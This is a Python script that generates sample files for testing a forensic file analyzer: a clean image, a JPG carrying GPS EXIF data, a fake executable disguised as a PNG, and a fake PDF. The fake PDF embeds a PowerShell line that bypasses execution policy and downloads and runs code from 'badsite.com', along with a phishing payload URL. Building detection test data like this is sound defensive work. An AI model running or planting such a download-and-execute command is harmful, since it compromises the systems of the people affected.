import os
import piexif
from PIL import Image

# Create a dedicated directory for our test files
TEST_DIR = "test_files"
os.makedirs(TEST_DIR, exist_ok=True)

print("=========================================")
print("  GENERATING FORENSIC ANALYSIS TEST FILES")
print("=========================================")

# -----------------------------------------------------------------------------
# 1. CLEAN FILE (Baseline control)
# -----------------------------------------------------------------------------
clean_file = os.path.join(TEST_DIR, "clean_file.png")
img = Image.new("RGB", (100, 100), color="blue")
img.save(clean_file)
print(f"[+] Created: {clean_file} (Clean PNG image)")

# -----------------------------------------------------------------------------
# 2. EXIF METADATA TEST FILE (GPS, Camera Model, Creation Date)
# -----------------------------------------------------------------------------
exif_file = os.path.join(TEST_DIR, "test_exif.jpg")
img_exif = Image.new("RGB", (100, 100), color="green")

# Build the EXIF dictionary structure using piexif
zeroth_ifd = {
    piexif.ImageIFD.Make: u"ForensicCam",
    piexif.ImageIFD.Model: u"FX-2026 Pro",
}

exif_ifd = {
    piexif.ExifIFD.DateTimeOriginal: u"2026:07:21 10:00:00",
}

gps_ifd = {
    piexif.GPSIFD.GPSLatitudeRef: "N",
    piexif.GPSIFD.GPSLatitude: ((37, 1), (46, 1), (29, 1)),   # 37° 46' 29" N
    piexif.GPSIFD.GPSLongitudeRef: "W",
    piexif.GPSIFD.GPSLongitude: ((122, 1), (25, 1), (9, 1)),  # 122° 25' 09" W
}

exif_dict = {"0th": zeroth_ifd, "Exif": exif_ifd, "GPS": gps_ifd}
exif_bytes = piexif.dump(exif_dict)

img_exif.save(exif_file, exif=exif_bytes)
print(f"[+] Created: {exif_file} (JPG with embedded GPS & Camera Metadata)")

# -----------------------------------------------------------------------------
# 3. EXTENSION SPOOFING TEST FILE (Executable disguised as a PNG)
# -----------------------------------------------------------------------------
spoofed_file = os.path.join(TEST_DIR, "fake_image.png")
# '4D 5A' is the MZ header for Windows Executables (.exe)
exe_magic_bytes = b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00"
fake_exe_payload = exe_magic_bytes + b"This is a fake executable binary payload."

with open(spoofed_file, "wb") as f:
    f.write(fake_exe_payload)
print(f"[+] Created: {spoofed_file} (EXE file spoofed with a .png extension)")

# -----------------------------------------------------------------------------
# 4. SUSPICIOUS STRINGS / URLs / POWERSHELL TEST FILE
# -----------------------------------------------------------------------------
suspicious_file = os.path.join(TEST_DIR, "document.pdf")
# Valid PDF Header (%PDF-1.4) + Suspicious ASCII payload
pdf_header = b"%PDF-1.4\n"
suspicious_payload = (
    b"Hello User, please view this document.\n"
    b"Download link: http://malicious-phishing-domain.com/payload.exe\n"
    b"Backup IP server: 192.168.1.150\n"
    b"Hidden command: powershell -ExecutionPolicy Bypass -Command Invoke-Expression (New-Object System.Net.WebClient).DownloadString('http://badsite.com')\n"
)

with open(suspicious_file, "wb") as f:
    f.write(pdf_header + suspicious_payload)
print(f"[+] Created: {suspicious_file} (PDF containing URLs, IPs & PowerShell strings)")

print("\n[✓] All test files successfully created in the 'test_files/' directory!")
print("Run analyzer against the folder: python analyzer.py test_files")